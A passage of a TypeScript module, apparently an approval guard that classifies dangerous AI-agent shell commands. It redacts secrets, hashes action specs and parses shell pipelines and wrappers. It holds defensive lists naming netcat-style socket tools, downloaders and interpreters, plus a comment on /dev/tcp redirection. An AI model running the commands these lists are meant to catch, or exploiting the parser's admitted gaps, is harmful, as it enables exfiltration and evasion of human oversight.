import type { ApprovalCategory, ApprovalRiskLevel, ApprovalSpec } from './events.js'

/**
 * 危险动作审批分类器 + 动作规格签名（CAS-279 Stage 3 / CAS-298 防御性加固）。
 *
 * 设计原则与安全边界说明：
 *   1. **纵深防御（Defense-in-Depth），而非绝对隔离**：由 `pi-extension/approval-guard.ts`
 *      在 `tool_call` 钩子中同步/阻塞判定，控制面与扩展两侧共享本模块。命令词法拆分、
 *      包装器展开与路径归一化属于静态启发式规则，无法取代操作系统/容器/权限/凭据 TTL
 *      等底层隔离边界，也不能覆盖任意动态变量求值、运行时符号链接或混淆载荷。
 *   2. **审批绑定具体动作规格（specHash）**：对 `toolName + category + action + target + canonicalInput`
 *      计算标准 SHA-256。换了任何参数（路径、URL、请求体、标志位），`specHash` 必然改变，
 *      旧批准自动失效不可复用。
 *   3. **零密钥泄露**：所有进入 UI、事件流与审计表的 `paramsSummary` / `target`
 *      均经过密钥脱敏（`sanitizeApprovalText`）。
 *   4. **零环境依赖**：纯 TypeScript 实现（内置 FIPS 180-4 SHA-256 与 POSIX 路径归一化），
 *      可同时运行于 Node ESM、Next.js 浏览器端与 pi jiti 扩展加载器。
 */

export const DEFAULT_APPROVAL_TIMEOUT_MS = 60_000
export const DEFAULT_CB_MAX_DENIALS = 3
export const DEFAULT_CB_MAX_DANGEROUS = 8

// ── 纯 TypeScript SHA-256（FIPS 180-4，前后端/jiti 通用） ─────────────

const K256 = new Uint32Array([
  0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
  0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
  0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
  0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
  0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
  0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
  0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
  0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
])

export function sha256Hex(input: string): string {
  const bytes = new TextEncoder().encode(input)
  const bitLen = bytes.length * 8
  const paddedLen = Math.ceil((bytes.length + 9) / 64) * 64
  const buf = new Uint8Array(paddedLen)
  buf.set(bytes)
  buf[bytes.length] = 0x80
  const view = new DataView(buf.buffer)
  view.setUint32(paddedLen - 8, Math.floor(bitLen / 0x100000000), false)
  view.setUint32(paddedLen - 4, bitLen >>> 0, false)

  let h0 = 0x6a09e667
  let h1 = 0xbb67ae85
  let h2 = 0x3c6ef372
  let h3 = 0xa54ff53a
  let h4 = 0x510e527f
  let h5 = 0x9b05688c
  let h6 = 0x1f83d9ab
  let h7 = 0x5be0cd19
  const w = new Uint32Array(64)

  for (let off = 0; off < paddedLen; off += 64) {
    for (let i = 0; i < 16; i++) w[i] = view.getUint32(off + i * 4, false)
    for (let i = 16; i < 64; i++) {
      const s0 = ((w[i - 15] >>> 7) | (w[i - 15] << 25)) ^ ((w[i - 15] >>> 18) | (w[i - 15] << 14)) ^ (w[i - 15] >>> 3)
      const s1 = ((w[i - 2] >>> 17) | (w[i - 2] << 15)) ^ ((w[i - 2] >>> 19) | (w[i - 2] << 13)) ^ (w[i - 2] >>> 10)
      w[i] = (w[i - 16] + s0 + w[i - 7] + s1) >>> 0
    }
    let a = h0, b = h1, c = h2, d = h3, e = h4, f = h5, g = h6, h = h7
    for (let i = 0; i < 64; i++) {
      const S1 = ((e >>> 6) | (e << 26)) ^ ((e >>> 11) | (e << 21)) ^ ((e >>> 25) | (e << 7))
      const ch = (e & f) ^ (~e & g)
      const t1 = (h + S1 + ch + K256[i] + w[i]) >>> 0
      const S0 = ((a >>> 2) | (a << 30)) ^ ((a >>> 13) | (a << 19)) ^ ((a >>> 22) | (a << 10))
      const maj = (a & b) ^ (a & c) ^ (b & c)
      const t2 = (S0 + maj) >>> 0
      h = g; g = f; f = e; e = (d + t1) >>> 0
      d = c; c = b; b = a; a = (t1 + t2) >>> 0
    }
    h0 = (h0 + a) >>> 0; h1 = (h1 + b) >>> 0; h2 = (h2 + c) >>> 0; h3 = (h3 + d) >>> 0
    h4 = (h4 + e) >>> 0; h5 = (h5 + f) >>> 0; h6 = (h6 + g) >>> 0; h7 = (h7 + h) >>> 0
  }

  return [h0, h1, h2, h3, h4, h5, h6, h7].map((n) => n.toString(16).padStart(8, '0')).join('')
}

/** 确定性规范化 JSON（键按字典序递归排序，保证参数顺序变化不影响等价判定、参数值变化必换哈希） */
export function canonicalJson(value: unknown): string {
  if (value === null || typeof value !== 'object') return JSON.stringify(value)
  if (Array.isArray(value)) return '[' + value.map((v) => canonicalJson(v)).join(',') + ']'
  const rec = value as Record<string, unknown>
  const keys = Object.keys(rec)
    .filter((k) => rec[k] !== undefined)
    .sort()
  return '{' + keys.map((k) => `${JSON.stringify(k)}:${canonicalJson(rec[k])}`).join(',') + '}'
}

/** 脱敏：绝不把 API Key / Bearer Token / 密码 / URL 凭据放进审批卡或审计日志 */
export function sanitizeApprovalText(raw: string, maxLen = 280): string {
  const redacted = raw
    .replace(/\bcrly_[0-9a-f]{64}\b/gi, '[redacted]')
    .replace(/([?&](?:api_?key|token|access_?token|auth_?token|secret|password|passwd|private_?key)=)[^&\s'"]+/gi, '$1***')
    .replace(/\b(sk-[A-Za-z0-9_-]{6})[A-Za-z0-9_-]{4,}\b/g, '$1***')
    .replace(/\b(e2b_[A-Za-z0-9_-]{6})[A-Za-z0-9_-]{4,}\b/g, '$1***')
    .replace(/\b(ark_[A-Za-z0-9_-]{6})[A-Za-z0-9_-]{4,}\b/g, '$1***')
    .replace(/\b(gh[pousr]_[A-Za-z0-9]{6})[A-Za-z0-9]{4,}\b/g, '$1***')
    .replace(/\b(AKIA[0-9A-Z]{6})[0-9A-Z]{6,}\b/g, '$1***')
    .replace(/(\bBearer\s+)[A-Za-z0-9._~+/=-]{6,}/gi, '$1***')
    .replace(
      /(\b(?:api[_-]?key|access[_-]?token|auth[_-]?token|token|secret|password|passwd|x-api-key)\s*[:=]\s*['"]?)[^\s'",&;]{4,}/gi,
      '$1***',
    )
    .replace(/(https?:\/\/[^:@/\s]+:)[^@/\s]+@/gi, '$1***@')
    .replace(/\s+/g, ' ')
    .trim()
  if (redacted.length <= maxLen) return redacted
  return redacted.slice(0, maxLen - 1) + '…'
}

export function normalizePosixPath(raw: string, cwd = '/home/user'): string {
  const trimmed = raw.trim().replace(/^['"]|['"]$/g, '')
  if (!trimmed) return ''
  let expanded = trimmed
  if (expanded === '~' || expanded === '$HOME' || expanded === '${HOME}') expanded = cwd
  else if (expanded.startsWith('~/')) expanded = `${cwd}/${expanded.slice(2)}`
  else if (expanded.startsWith('$HOME/')) expanded = `${cwd}/${expanded.slice(6)}`
  else if (expanded.startsWith('${HOME}/')) expanded = `${cwd}/${expanded.slice(8)}`
  const combined = expanded.startsWith('/') ? expanded : `${cwd}/${expanded}`
  const segs: string[] = []
  for (const part of combined.split('/')) {
    if (!part || part === '.') continue
    if (part === '..') segs.pop()
    else segs.push(part)
  }
  return '/' + segs.join('/')
}

// ── Shell 管道/语句拆分与启发式解析（识别引号、重定向、子替换与常见包装器） ──

const SECRET_QUERY = /[?&](?:api_?key|token|access_?token|auth_?token|secret|password|passwd|private_?key)=/i
const MAX_SHELL_DEPTH = 5
const MAX_WRAPPER_UNWRAPS = 16

const SHELL_INTERPRETERS = new Set(['sh', 'bash', 'zsh', 'dash', 'ksh', 'ash', 'csh', 'tcsh', 'fish'])
const SCRIPT_INTERPRETERS = new Set([
  'python',
  'python3',
  'python2',
  'node',
  'deno',
  'bun',
  'perl',
  'ruby',
  'php',
  'lua',
  'pwsh',
  'powershell',
])
const DOWNLOADER_CMDS = new Set(['curl', 'wget', 'http', 'xh', 'fetch', 'aria2c', 'lwp-request'])
const SOCKET_TOOL_CMDS = new Set([
  'nc',
  'ncat',
  'netcat',
  'nc.openbsd',
  'nc.traditional',
  'cryptcat',
  'socat',
  'telnet',
  'websocat',
  'gnutls-cli',
  'gnutls-serv',
])
const NETWORK_CLIENT_CMDS = new Set([
  ...DOWNLOADER_CMDS,
  ...SOCKET_TOOL_CMDS,
  'ssh',
  'scp',
  'sftp',
  'ftp',
  'tftp',
  'lftp',
  'rsync',
  'sendmail',
  'mail',
  'mailx',
  'msmtp',
  'dig',
  'nslookup',
  'host',
  'ping',
])

interface ShellRedirection {
  kind: 'in' | 'out' | 'in_out'
  target: string
}

interface ShellSegment {
  raw: string
  rawTokens: string[]
  tokens: string[]
  cmd: string
  redirections: ShellRedirection[]
  substitutions: string[]
  processSubs: string[]
  subInputFiles: string[]
  isLookupOnly?: boolean
}

interface ShellPipeline {
  stages: ShellSegment[]
}

interface ParsedShell {
  pipelines: ShellPipeline[]
  nestedPipelines: ShellPipeline[]
}

function findMatchingParen(src: string, openIdx: number): number {
  let depth = 1
  let quote: "'" | '"' | null = null
  let escaped = false
  for (let i = openIdx + 1; i < src.length; i++) {
    const ch = src[i]
    if (escaped) {
      escaped = false
      continue
    }
    if (ch === '\\' && quote !== "'") {
      escaped = true
      continue
    }
    if (quote) {
      if (ch === quote) quote = null
      continue
    }
    if (ch === "'" || ch === '"') {
      quote = ch
      continue
    }
    if (ch === '(') depth++
    else if (ch === ')') {
      depth--
      if (depth === 0) return i
    }
  }
  return -1
}

function findMatchingBacktick(src: string, openIdx: number): number {
  let escaped = false
  for (let i = openIdx + 1; i < src.length; i++) {
    const ch = src[i]
    if (escaped) {
      escaped = false
      continue
    }
    if (ch === '\\') {
      escaped = true
      continue
    }
    if (ch === '`') return i
  }
  return -1
}

/** 仅从非单引号区域提取 $(...)、`...` 及 <(...)/ >(...) 子命令 */
function extractShellSubstitutions(segment: string): {
  substitutions: string[]
  processSubs: string[]
  subInputFiles: string[]
} {
  const substitutions: string[] = []
  const processSubs: string[] = []
  const subInputFiles: string[] = []
  let quote: "'" | '"' | null = null
  let escaped = false

  for (let i = 0; i < segment.length; i++) {
    const ch = segment[i]
    const next = segment[i + 1]
    if (escaped) {
      escaped = false
      continue
    }
    if (ch === '\\' && quote !== "'") {
      escaped = true
      continue
    }
    if (quote === "'") {
      if (ch === "'") quote = null
      continue
    }
    if (ch === "'" && !quote) {
      quote = "'"
      continue
    }
    if (ch === '"') {
      quote = quote === '"' ? null : '"'
      continue
    }
    if (ch === '$' && next === '(' && segment[i + 2] !== '(') {
      const end = findMatchingParen(segment, i + 1)
      if (end > i + 2) {
        const inner = segment.slice(i + 2, end).trim()
        if (inner.startsWith('<')) {
          const target = inner.slice(1).trim().replace(/^['"]|['"]$/g, '')
          if (target) subInputFiles.push(target)
        } else if (inner) {
          substitutions.push(inner)
        }
        i = end
        continue
      }
    }
    if (!quote && (ch === '<' || ch === '>') && next === '(') {
      const end = findMatchingParen(segment, i + 1)
      if (end > i + 2) {
        const inner = segment.slice(i + 2, end).trim()
        if (inner) {
          processSubs.push(inner)
          substitutions.push(inner)
        }
        i = end
        continue
      }
    }
    if (ch === '`') {
      const end = findMatchingBacktick(segment, i)
      if (end > i + 1) {
        const inner = segment.slice(i + 1, end).trim()
        if (inner) substitutions.push(inner)
        i = end
        continue
      }
    }
  }
  return { substitutions, processSubs, subInputFiles }
}

/** 识别引号外的重定向符号并剥离其目标，避免把 echo "a > ~/.bashrc" 误判为重定向 */
function extractAndStripRedirections(segment: string): {
  cleaned: string
  redirections: ShellRedirection[]
} {
  const redirections: ShellRedirection[] = []
  let out = ''
  let quote: "'" | '"' | null = null
  let escaped = false
  let i = 0

  while (i < segment.length) {
    const ch = segment[i]
    const next = segment[i + 1]

    if (escaped) {
      out += ch
      escaped = false
      i++
      continue
    }
    if (ch === '\\' && quote !== "'") {
      out += ch
      escaped = true
      i++
      continue
    }
    if (quote) {
      out += ch
      if (ch === quote) quote = null
      i++
      continue
    }
    if (ch === "'" || ch === '"') {
      out += ch
      quote = ch
      i++
      continue
    }
    // 跳过 $(...) / <(...) / >(...) 整体，不拆里面的重定向
    if ((ch === '$' || ch === '<' || ch === '>') && next === '(') {
      const end = findMatchingParen(segment, i + 1)
      if (end > i) {
        out += segment.slice(i, end + 1)
        i = end + 1
        continue
      }
    }
    if (ch === '`') {
      const end = findMatchingBacktick(segment, i)
      if (end > i) {
        out += segment.slice(i, end + 1)
        i = end + 1
        continue
      }
    }

    // 匹配可选文件描述符前缀（仅在空白或行首之后）+ 重定向运算符
    let fdLen = 0
    if (/[0-9]/.test(ch)) {
      const prev = i > 0 ? segment[i - 1] : ''
      if (!prev || /\s/.test(prev) || prev === '(' || prev === '{') {
        let j = i
        while (j < segment.length && /[0-9]/.test(segment[j])) j++
        if (segment[j] === '>' || segment[j] === '<') fdLen = j - i
      }
    }

    const opStart = i + fdLen
    const c0 = segment[opStart]
    const c1 = segment[opStart + 1]
    const c2 = segment[opStart + 2]

    let opLen = 0
    let kind: 'in' | 'out' | 'in_out' | null = null
    let isFdDup = false

    if (fdLen === 0 && c0 === '&' && c1 === '>' && c2 === '>') {
      opLen = 3
      kind = 'out'
    } else if (fdLen === 0 && c0 === '&' && c1 === '>') {
      opLen = 2
      kind = 'out'
    } else if (c0 === '<' && c1 === '>') {
      opLen = 2
      kind = 'in_out'
    } else if (c0 === '>' && (c1 === '>' || c1 === '|')) {
      opLen = 2
      kind = 'out'
    } else if (c0 === '>' && c1 === '&') {
      opLen = 2
      kind = 'out'
      isFdDup = true
    } else if (c0 === '<' && c1 === '&') {
      opLen = 2
      kind = 'in'
      isFdDup = true
    } else if (c0 === '>' && c1 !== '(') {
      opLen = 1
      kind = 'out'
    } else if (c0 === '<' && c1 !== '<' && c1 !== '(') {
      opLen = 1
      kind = 'in'
    }

    if (kind && opLen > 0) {
      let j = opStart + opLen
      while (j < segment.length && /\s/.test(segment[j])) j++
      let target = ''
      let tQuote: "'" | '"' | null = null
      let tEsc = false
      while (j < segment.length) {
        const tc = segment[j]
        if (tEsc) {
          target += tc
          tEsc = false
          j++
          continue
        }
        if (tc === '\\' && tQuote !== "'") {
          tEsc = true
          j++
          continue
        }
        if (tQuote) {
          if (tc === tQuote) tQuote = null
          else target += tc
          j++
          continue
        }
        if (tc === "'" || tc === '"') {
          tQuote = tc
          j++
          continue
        }
        if (/\s/.test(tc) || tc === ';' || tc === '|' || tc === '&' || tc === ')' || tc === '}') break
        target += tc
        j++
      }
      if (target) {
        // 跳过纯 fd 复制（如 2>&1、0>&1、<&-），但保留 >& /dev/tcp/... 或 >& file
        if (!(isFdDup && (/^\d+$/.test(target) || target === '-'))) {
          redirections.push({ kind, target })
        }
      }
      out += ' '
      i = j
      continue
    }

    out += ch
    i++
  }

  return { cleaned: out, redirections }
}

/** 切分管道列表（支持 ; / && / || / \n / 后台 &）与单条管道内的多阶段（| / |&） */
function splitRawPipelines(command: string): string[][] {
  const pipelines: string[][] = []
  let curStages: string[] = []
  let cur = ''
  let quote: "'" | '"' | null = null
  let escaped = false

  const flushStage = () => {
    const t = cur.trim()
    if (t) curStages.push(t)
    cur = ''
  }
  const flushPipeline = () => {
    flushStage()
    if (curStages.length) pipelines.push(curStages)
    curStages = []
  }

  for (let i = 0; i < command.length; i++) {
    const ch = command[i]
    const next = command[i + 1]
    const prev = i > 0 ? command[i - 1] : ''

    if (escaped) {
      cur += ch
      escaped = false
      continue
    }
    if (ch === '\\' && quote !== "'") {
      cur += ch
      escaped = true
      continue
    }
    if (quote) {
      cur += ch
      if (ch === quote) quote = null
      continue
    }
    if (ch === "'" || ch === '"') {
      cur += ch
      quote = ch
      continue
    }
    // 保留 $(...) / <(...) / >(...) 整体不被外层 ; / | 拆断
    if ((ch === '$' || ch === '<' || ch === '>') && next === '(') {
      const end = findMatchingParen(command, i + 1)
      if (end > i) {
        cur += command.slice(i, end + 1)
        i = end
        continue
      }
    }
    if (ch === '`') {
      const end = findMatchingBacktick(command, i)
      if (end > i) {
        cur += command.slice(i, end + 1)
        i = end
        continue
      }
    }
    if (ch === '\n' || ch === ';') {
      flushPipeline()
      continue
    }
    if ((ch === '&' && next === '&') || (ch === '|' && next === '|')) {
      flushPipeline()
      i++
      continue
    }
    // 单独后台运行符 &（排除 >& / <& / &>）
    if (ch === '&' && prev !== '>' && prev !== '<' && next !== '>') {
      flushPipeline()
      continue
    }
    if (ch === '|' && prev !== '>') {
      flushStage()
      if (next === '&') i++
      continue
    }
    cur += ch
  }
  flushPipeline()
  return pipelines
}

function stripGroupDelimiters(raw: string): string {
  let s = raw.trim()
  for (let n = 0; n < 4; n++) {
    const prev = s
    if (s.startsWith('(') && !s.startsWith('((')) s = s.slice(1).trim()
    if (s.startsWith('{') && (s.length === 1 || /\s/.test(s[1]))) s = s.slice(1).trim()
    if (s.endsWith(')') && !s.endsWith('))')) {
      // 仅在圆括号未成对闭合时剥离孤立的尾部 )
      let balance = 0
      let q: "'" | '"' | null = null
      for (let i = 0; i < s.length; i++) {
        const c = s[i]
        if (q) {
          if (c === q) q = null
          continue
        }
        if (c === "'" || c === '"') q = c
        else if (c === '(') balance++
        else if (c === ')') balance--
      }
      if (balance < 0) s = s.slice(0, -1).trim()
    }
    if (s.endsWith('}') && (s.length === 1 || /[\s;]/.test(s[s.length - 2]))) {
      let balance = 0
      for (const c of s) {
        if (c === '{') balance++
        else if (c === '}') balance--
      }
      if (balance < 0) s = s.slice(0, -1).trim()
    }
    if (s === prev) break
  }
  return s
}

function tokenizeShell(segment: string): string[] {
  const tokens: string[] = []
  let cur = ''
  let quote: "'" | '"' | null = null
  let escaped = false
  let inToken = false

  for (let i = 0; i < segment.length; i++) {
    const ch = segment[i]
    if (escaped) {
      cur += ch
      escaped = false
      inToken = true
      continue
    }
    if (ch === '\\' && quote !== "'") {
      escaped = true
      inToken = true
      continue
    }
    if (quote) {
      if (ch === quote) quote = null
      else cur += ch
      inToken = true
      continue
    }
    if (ch === "'" || ch === '"') {
      quote = ch
      inToken = true
      continue
    }
    if (/\s/.test(ch)) {
      if (inToken) {
        tokens.push(cur)
        cur = ''
        inToken = false
      }
      continue
    }
    cur += ch
    inToken = true
  }
  if (inToken) tokens.push(cur)
  return tokens
}

function baseName(p: string): string {
  const parts = p.split('/')
  return parts[parts.length - 1] || p
}

/**
 * 展开常见透明包装器（支持串联，如 `FOO=1 env nice -n 5 nohup timeout 10 rm -f a.txt`、
 * `xargs -0 rm -f`、`stdbuf -oL nc ...`、`busybox nc ...`）。
 * 显式识别 `command -v` / `command -V` 只读查询，避免误报。
 */
function unwrapCommandTokens(rawTokens: string[]): {
  tokens: string[]
  extraSubcommands: string[]
  isLookupOnly?: boolean
} {
  let idx = 0
  const extraSubcommands: string[] = []

  for (let iter = 0; iter < MAX_WRAPPER_UNWRAPS && idx < rawTokens.length; iter++) {
    const startIdx = idx

    while (idx < rawTokens.length && (rawTokens[idx] === '!' || /^[A-Za-z_][A-Za-z0-9_]*=/.test(rawTokens[idx]))) {
      idx++
    }
    if (idx >= rawTokens.length) break

    const w = baseName(rawTokens[idx])

    if (w === 'env') {
      idx++
      while (idx < rawTokens.length) {
        const t = rawTokens[idx]
        if (t === '--') {
          idx++
          break
        }
        if (/^[A-Za-z_][A-Za-z0-9_]*=/.test(t)) {
          idx++
          continue
        }
        if (t === '-u' || t === '-C' || t === '--unset' || t === '--chdir') {
          idx += 2
          continue
        }
        if (t === '-S' || t === '--split-string') {
          if (rawTokens[idx + 1]) extraSubcommands.push(rawTokens[idx + 1])
          idx += 2
          continue
        }
        if (t.startsWith('--split-string=')) {
          const v = t.slice('--split-string='.length)
          if (v) extraSubcommands.push(v)
          idx++
          continue
        }
        if (t.startsWith('-S') && t.length > 2) {
          extraSubcommands.push(t.slice(2))
          idx++
          continue
        }
        if (t.startsWith('-')) {
          idx++
          continue
        }
        break
      }
      continue
    }

    if (w === 'command') {
      idx++
      let lookupOnly = false
      while (idx < rawTokens.length && rawTokens[idx].startsWith('-')) {
        const t = rawTokens[idx]
        idx++
        if (t === '--') break
        if (/^-[a-zA-Z]*[vV]/.test(t)) lookupOnly = true
      }
      if (lookupOnly) return { tokens: [], extraSubcommands, isLookupOnly: true }
      continue
    }

    if (w === 'builtin' || w === 'nohup' || w === 'busybox') {
      idx++
      if (rawTokens[idx] === '--') idx++
      continue
    }

    if (w === 'exec') {
      idx++
      while (idx < rawTokens.length && rawTokens[idx].startsWith('-')) {
        const t = rawTokens[idx]
        idx++
        if (t === '--') break
        if (t === '-a' && idx < rawTokens.length) idx++
      }
      continue
    }

    if (w === 'time') {
      idx++
      while (idx < rawTokens.length && rawTokens[idx].startsWith('-')) {
        const t = rawTokens[idx]
        idx++
        if (t === '--') break
        if ((t === '-f' || t === '-o' || t === '--format' || t === '--output') && idx < rawTokens.length) idx++
      }
      continue
    }

    if (w === 'nice') {
      idx++
      while (idx < rawTokens.length && rawTokens[idx].startsWith('-')) {
        const t = rawTokens[idx]
        idx++
        if (t === '--') break
        if ((t === '-n' || t === '--adjustment') && idx < rawTokens.length) idx++
      }
      continue
    }

    if (w === 'ionice') {
      idx++
      let pidMode = false
      while (idx < rawTokens.length && rawTokens[idx].startsWith('-')) {
        const t = rawTokens[idx]
        idx++
        if (t === '--') break
        if (t === '-p' || t === '--pid') pidMode = true
        if ((t === '-c' || t === '-n' || t === '--class' || t === '--classdata') && idx < rawTokens.length) idx++
      }
      if (pidMode) return { tokens: [], extraSubcommands }
      continue
    }

    if (w === 'stdbuf') {
      idx++
      while (idx < rawTokens.length && rawTokens[idx].startsWith('-')) {
        const t = rawTokens[idx]
        idx++
        if (t === '--') break
        if ((t === '-i' || t === '-o' || t === '-e' || t === '--input' || t === '--output' || t === '--error') && idx < rawTokens.length) {
          idx++
        }
      }
      continue
    }

    if (w === 'timeout') {
      idx++
      while (idx < rawTokens.length && rawTokens[idx].startsWith('-')) {
        const t = rawTokens[idx]
        idx++
        if (t === '--') break
        if ((t === '-k' || t === '--kill-after' || t === '-s' || t === '--signal') && idx < rawTokens.length) idx++
      }
      // 跳过 timeout 的 DURATION 位置参数（如 10 / 5s / 1.5m）
      if (idx < rawTokens.length) idx++
      continue
    }

    if (w === 'setsid') {
      idx++
      while (idx < rawTokens.length && rawTokens[idx].startsWith('-')) {
        const t = rawTokens[idx]
        idx++
        if (t === '--') break
      }
      continue
    }

    if (w === 'chrt' || w === 'taskset') {
      idx++
      let pidMode = false
      while (idx < rawTokens.length && rawTokens[idx].startsWith('-')) {
        const t = rawTokens[idx]
        idx++
        if (t === '--') break
        if (t === '-p' || t === '--pid') pidMode = true
      }
      if (pidMode) return { tokens: [], extraSubcommands }
      if (idx < rawTokens.length) idx++
      continue
    }

    if (w === 'flock') {
      idx++
      while (idx < rawTokens.length && rawTokens[idx].startsWith('-')) {
        const t = rawTokens[idx]
        idx++
        if (t === '--') break
        if ((t === '-w' || t === '--wait' || t === '-E' || t === '--conflict-exit-code') && idx < rawTokens.length) idx++
      }
      if (idx < rawTokens.length) idx++ // lockfile
      if (rawTokens[idx] === '-c' && rawTokens[idx + 1]) {
        extraSubcommands.push(rawTokens[idx + 1])
        return { tokens: [], extraSubcommands }
      }
      continue
    }

    if (w === 'watch') {
      idx++
      let execMode = false
      while (idx < rawTokens.length && rawTokens[idx].startsWith('-')) {
        const t = rawTokens[idx]
        idx++
        if (t === '--') break
        if (t === '-x' || t === '--exec') execMode = true
        if ((t === '-n' || t === '--interval') && idx < rawTokens.length) idx++
      }
      if (!execMode && idx < rawTokens.length) {
        extraSubcommands.push(rawTokens.slice(idx).join(' '))
        return { tokens: [], extraSubcommands }
      }
      continue
    }

    if (w === 'xargs') {
      idx++
      while (idx < rawTokens.length && rawTokens[idx].startsWith('-')) {
        const t = rawTokens[idx]
        idx++
        if (t === '--') break
        if (
          [
            '-a', '--arg-file', '-d', '--delimiter', '-E', '-e', '-I', '-L', '--max-lines',
            '-n', '--max-args', '-P', '--max-procs', '-s', '--max-chars', '--process-slot-var',
          ].includes(t) &&
          idx < rawTokens.length
        ) {
          idx++
        }
      }
      // 裸 xargs 默认等价于 echo，无危险命令
      if (idx >= rawTokens.length) return { tokens: [], extraSubcommands }
      continue
    }

    if (w === 'strace' || w === 'ltrace') {
      idx++
      let attachOnly = false
      while (idx < rawTokens.length && rawTokens[idx].startsWith('-')) {
        const t = rawTokens[idx]
        idx++
        if (t === '--') break
        if (t === '-p') {
          attachOnly = true
          if (idx < rawTokens.length) idx++
          continue
        }
        if (['-o', '-e', '-s', '-u', '-P', '-S', '-E', '-I', '-X', '-a', '-b', '-O'].includes(t) && idx < rawTokens.length) {
          idx++
        }
      }
      if (attachOnly && idx >= rawTokens.length) return { tokens: [], extraSubcommands }
      continue
    }

    if (w === 'sshpass') {
      idx++
      while (idx < rawTokens.length && rawTokens[idx].startsWith('-')) {
        const t = rawTokens[idx]
        idx++
        if (t === '--') break
        if (['-p', '-f', '-d', '-P'].includes(t) && idx < rawTokens.length) idx++
      }
      continue
    }

    if (idx === startIdx) break
  }

  return { tokens: rawTokens.slice(idx), extraSubcommands }
}

/** 提取 sudo / doas 包装的内层命令 token（不丢弃外层 sudo 自身判定） */
function unwrapPrivilegeTokens(cmd: string, args: string[]): string[] {
  let idx = 0
  const argTaking =
    cmd === 'sudo'
      ? new Set(['-u', '-g', '-C', '-h', '-p', '-r', '-t', '-T', '-U', '-D', '-R', '--user', '--group', '--host', '--prompt', '--chroot', '--chdir'])
      : new Set(['-u', '-C'])
  while (idx < args.length) {
    const t = args[idx]
    if (t === '--') {
      idx++
      break
    }
    if (/^[A-Za-z_][A-Za-z0-9_]*=/.test(t)) {
      idx++
      continue
    }
    if (t.startsWith('-')) {
      idx++
      if (argTaking.has(t) && idx < args.length) idx++
      continue
    }
    break
  }
  return args.slice(idx)
}

/** 查找 shell -c / -lc / -ec 或 script -c / --command 的内联脚本文本 */
function extractDashCScript(tokens: string[]): string | null {
  for (let i = 1; i < tokens.length; i++) {
    const t = tokens[i]
    if (t === '--') break
    if (t === '-o' || t === '+o') {
      i++
      continue
    }
    if (t.startsWith('--command=')) return t.slice('--command='.length) || null
    if (t === '--command' && tokens[i + 1]) return tokens[i + 1]
    if (/^-[a-zA-Z]*c[a-zA-Z]*$/.test(t) && !t.startsWith('--')) {
      return tokens[i + 1] ?? null
    }
  }
  return null
}

/** 提取 find ... -exec/-execdir/-ok/-okdir <cmd...> ;|+ 中的子命令 */
function extractFindExecSubcommands(args: string[]): string[][] {
  const out: string[][] = []
  for (let i = 0; i < args.length; i++) {
    if (args[i] === '-exec' || args[i] === '-execdir' || args[i] === '-ok' || args[i] === '-okdir') {
      const sub: string[] = []
      let j = i + 1
      while (j < args.length && args[j] !== ';' && args[j] !== '+') {
        sub.push(args[j])
        j++
      }
      if (sub.length) out.push(sub)
      i = j
    }
  }
  return out
}

function makeSegmentFromTokens(raw: string, rawTokens: string[], redirections: ShellRedirection[], subs: {
  substitutions: string[]
  processSubs: string[]
  subInputFiles: string[]
}): { segment: ShellSegment | null; extraSubcommands: string[] } {
  const unwrapped = unwrapCommandTokens(rawTokens)
  const cmd = unwrapped.tokens.length ? baseName(unwrapped.tokens[0]) : ''
  const segment: ShellSegment = {
    raw,
    rawTokens,
    tokens: unwrapped.tokens,
    cmd,
    redirections,
    substitutions: subs.substitutions,
    processSubs: subs.processSubs,
    subInputFiles: subs.subInputFiles,
    isLookupOnly: unwrapped.isLookupOnly,
  }
  if (!cmd && !redirections.length && !subs.substitutions.length && !subs.subInputFiles.length) {
    return { segment: null, extraSubcommands: unwrapped.extraSubcommands }
  }
  return { segment, extraSubcommands: unwrapped.extraSubcommands }
}

class InspectionLimit extends Error {}
function parseShellCommand(command: string, depth = 0, budget = { remaining: 131072 }): ParsedShell {
  budget.remaining -= command.length
  if (budget.remaining < 0 || depth > MAX_SHELL_DEPTH) throw new InspectionLimit()
  const pipelines: ShellPipeline[] = []
  const nestedPipelines: ShellPipeline[] = []
  if (depth > MAX_SHELL_DEPTH || !command.trim()) return { pipelines, nestedPipelines }

  const rawPipelines = splitRawPipelines(command)
  if (rawPipelines.length > 256 || rawPipelines.some(p => p.length > 128)) throw new InspectionLimit()

  const addNestedFromText = (text: string) => {
    if (!text.trim()) return
    const sub = parseShellCommand(text, depth + 1, budget)
    nestedPipelines.push(...sub.pipelines, ...sub.nestedPipelines)
  }

  let nesting = depth
  const addNestedFromTokens = (raw: string, toks: string[]) => {
    if (!toks.length) return
    if (++nesting > MAX_SHELL_DEPTH || (budget.remaining -= raw.length) < 0) throw new InspectionLimit()
    const { segment, extraSubcommands } = makeSegmentFromTokens(raw, toks, [], {
      substitutions: [],
      processSubs: [],
      subInputFiles: [],
    })
    for (const ex of extraSubcommands) addNestedFromText(ex)
    if (segment) {
      nestedPipelines.push({ stages: [segment] })
      inspectNestedSegment(segment)
    }
    nesting--
  }

  const inspectNestedSegment = (seg: ShellSegment) => {
    if (seg.isLookupOnly) return
    const { cmd, tokens } = seg
    if (SHELL_INTERPRETERS.has(cmd)) {
      const inner = extractDashCScript(tokens)
      if (inner) addNestedFromText(inner)
    } else if (cmd === 'eval' && tokens.length > 1) {
      addNestedFromText(tokens.slice(1).join(' '))
    } else if (cmd === 'script') {
